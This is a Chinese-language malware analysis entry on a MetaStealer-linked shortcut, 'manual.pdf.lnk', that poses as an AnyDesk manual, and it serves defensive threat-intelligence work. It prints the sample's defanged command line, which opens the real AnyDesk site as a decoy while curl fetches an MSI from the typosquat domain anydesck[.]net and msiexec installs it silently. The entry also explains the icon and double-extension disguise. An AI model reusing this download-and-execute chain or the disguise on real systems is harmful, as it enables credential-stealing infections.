# [sample] MetaStealer 仿冒 AnyDesk 拼写劫持快捷方式样本（manual.pdf.lnk · 借真官网掩护并从 anydesck[.]net 拉取伪 PDF 实为 MSI 静默安装 · 7e842508）

* **攻击类型**：其他用户行为诱骗（Windows LNK 快捷方式双扩展名与 Edge 图标伪装 + 真实官网视觉掩护与拼写劫持域 MSI 静默安装 / Masqueraded LNK + Typosquat Downloader） · 将指向 `cmd.exe` 的快捷方式命名为 `manual.pdf.lnk` 并借用 `msedge.exe` 图标伪装为操作手册 PDF，双击后在最小化窗口中启动 `Edge` 打开真正的 `anydesk[.]com` 官网麻痹受害者，同时调用 `curl` 从拼写劫持域名 `anydesck[.]net` 下载伪装为 `setup.pdf` 的 MSI 包至 `%TEMP%\bosfortuy.ms` 并执行 `msiexec /qn` 静默安装
* **活跃时间与地区**：2025-10-29 首次捕获（MalwareBazaar 归档；LNK 元数据访问时间戳 `2025-10-28T15:23:08Z`） · 面向 Windows 桌面端用户（原档案关联 `MetaStealer` 商业窃密分发活动，且构建机标识 `desktop-gm3ka0f` 与同批 `bf90501b` 样本一致）；具体受害国家、感染量与涉案金额未在公开样本档案中披露
* **涉事软件与样本**：
  * **诱饵载体文件名**：`manual.pdf.lnk`（原档案与 MalwareBazaar 记录交付文件名；`2,965` 字节 Windows Shell Link `.lnk`，魔数 `0x4C000000`，图标指向 `msedge.exe` 索引 `11`，窗口模式 `SW_SHOWMINNOACTIVE = 7`）
  * **构建主机追踪指纹（静态提取自 TrackerDataBlock）**：`desktop-gm3ka0f`
  * **合法掩护域名**：`hxxps://anydesk[.]com`（借 Edge 打开正版 AnyDesk 网站转移视线）
  * **恶意下载端点与落盘文件（已去活）**：`hxxps://anydesck[.]net/download/setup[.]pdf`（比正版多一个字母 `c` 的拼写劫持域名） -> 落盘路径 `%TEMP%\bosfortuy.ms`（远端二级 MSI 载荷未包含于本地 `.lnk` 归档内）
  * **恶意家族与归属标签**：`MetaStealer-AnyDeskSpoof-LNK`（MalwareBazaar 归档标签：`lnk, metastealer`；注：`.lnk` 本身不含二阶段 PE 字节，家族归属源自情报标签）
  * **SHA-256**：`7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651`
  * **本地样本总库**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/MetaStealer-AnyDeskSpoof-LNK_7e842508efd5_7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/MetaStealer-AnyDeskSpoof-LNK_7e842508efd53126.lnk`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：以“软件说明手册”双扩展名 `.pdf.lnk` 结合浏览器图标诱导双击

* **行为序列与强迫交互**：
  1. 依据原档案与 MalwareBazaar 归档记录，攻击者围绕远程协助软件 AnyDesk 主题投递 `manual.pdf.lnk`（`2,965` 字节）。
  2. 快捷方式在二进制属性中将 `IconLocation` 显式指向 `%ProgramFiles%\Microsoft\Edge\Application\msedge.exe`（索引 `11`），结合 Windows 默认隐藏 `.lnk` 扩展名特性，使其在资源管理器中呈现为 Edge 关联的 `manual.pdf` 手册图标。
* **真实诱骗原话 / 界面文案**：

> **【诱饵文件名与快捷方式图标伪装（源自归档记录与 LNK 属性表）】**
> * `"manual.pdf"`（英语：“操作手册.pdf”；实际后缀为隐藏的 `.lnk`）

#### 阶段 2：最小化终端弹窗同时打开真正 `anydesk.com` 官网制造正常访问假象

* **行为序列与强迫交互**：
  1. 用户双击运行后，`ShowCommand = 7`（`SW_SHOWMINNOACTIVE`）使 `cmd.exe` 以非激活最小化方式启动，避免命令行黑框抢占焦点。
  2. 命令链第一段执行 `start msedge hxxps://anydesk[.]com`，在前台唤起 Microsoft Edge 并加载正版 AnyDesk 官方网站，让受害者误以为双击手册后正常跳转到了官方支持页面。
* **真实诱骗原话 / 界面文案**：原文未披露浏览器内跳转后的额外诱骗页面文案（直接加载正版 `anydesk.com` 作为视觉掩护）。

#### 阶段 3：后台从拼写劫持域 `anydesck[.]net` 下载伪 PDF 并静默执行 MSI 安装

* **行为序列与强迫交互**：
  1. 在浏览器打开官网掩护的同时，同一条命令行继续在后台调用系统自带 `curl -sLo %TEMP%\bosfortuy.ms hxxps://anydesck[.]net/download/setup[.]pdf`，从一字母之差的仿冒域 `anydesck[.]net` 静默拉取伪装成 `setup.pdf` 的安装包至临时目录 `%TEMP%\bosfortuy.ms`。
  2. 随后链式调用 `msiexec /i %TEMP%\bosfortuy.ms /qn | Taskkill /f /im cmd.exe`，以无界面静默参数 `/qn` 安装该 MSI 载荷并立即强杀 `cmd.exe` 销毁残留窗口；依据原档案与 MalwareBazaar `metastealer` 情报归属，二阶段载荷用于植入 `MetaStealer` 收割终端浏览器凭据与加密钱包数据。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **Windows Shell Link（`.lnk`）核心结构字段（实样 `7e842508...lnk`，2,965 字节）**：
  * **LinkFlags**：`0x000042FB`（启用 `HasLinkTargetIDList`、`HasLinkInfo`、`HasRelativePath`、`HasWorkingDir`、`HasArguments`、`HasIconLocation`、`IsUnicode` 等标志位）。
  * **目标与追踪块**：`LinkInfo` 指向 `C:\Windows\System32\cmd.exe`，`RelativePath` 使用相对路径 `..\..\..\Windows\System32\cmd.exe`；`ExtraData` 内含 `EnvironmentVariableDataBlock`（`%comspec%`、`%ProgramFiles%\Microsoft\Edge\Application\msedge.exe`）与 `TrackerDataBlock`（`MachineID = desktop-gm3ka0f`）。
* **内嵌明文执行链（提取自 LNK `Arguments` 字段，URL 已做去活处理）**：

```text
Target      : C:\Windows\System32\cmd.exe (RelativePath: ..\..\..\Windows\System32\cmd.exe)
ShowCommand : 7 (SW_SHOWMINNOACTIVE)
Icon        : C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe,11
MachineID   : desktop-gm3ka0f
Arguments   : /k  start msedge hxxps://anydesk[.]com & curl -sLo %TEMP%\bosfortuy.ms hxxps://anydesck[.]net/download/setup[.]pdf & msiexec /i %TEMP%\bosfortuy.ms /qn | Taskkill /f /im cmd[.]exe
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇依据原有样本档案及本地实样 `MetaStealer-AnyDeskSpoof-LNK_7e842508efd53126.lnk` 静态解析整理）
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651/](https://bazaar.abuse.ch/sample/7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651/)（来源池：`live_malwarebazaar`；原档案记录交付名 `manual.pdf.lnk`）
  * **SHA-256**：`7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/MetaStealer-AnyDeskSpoof-LNK_7e842508efd5_7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/MetaStealer-AnyDeskSpoof-LNK_7e842508efd53126.lnk`
  * **关联本地历史归档路径**：[7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651.lnk](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/7e842508efd53126/7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651.lnk)；[7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651.zip)
